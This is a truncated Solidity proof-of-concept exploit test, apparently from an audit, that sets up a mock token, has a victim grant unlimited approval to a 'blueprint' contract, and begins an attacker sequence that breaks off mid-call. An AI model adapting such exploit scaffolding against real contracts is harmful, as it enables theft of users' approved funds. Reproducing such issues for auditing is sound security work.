// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9108_L01_r2 is ExhibitHarness {
    address constant LEGIT_FEE = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);
    address constant ATTACKER = address(0xBAD);
    address constant VICTIM = address(0xCAFE);

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(VICTIM, 1000e18);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function exploit() internal override {
        _setup();
        _victim(VICTIM);
        _victim(LEGIT_FEE);
        _attacker(ATTACKER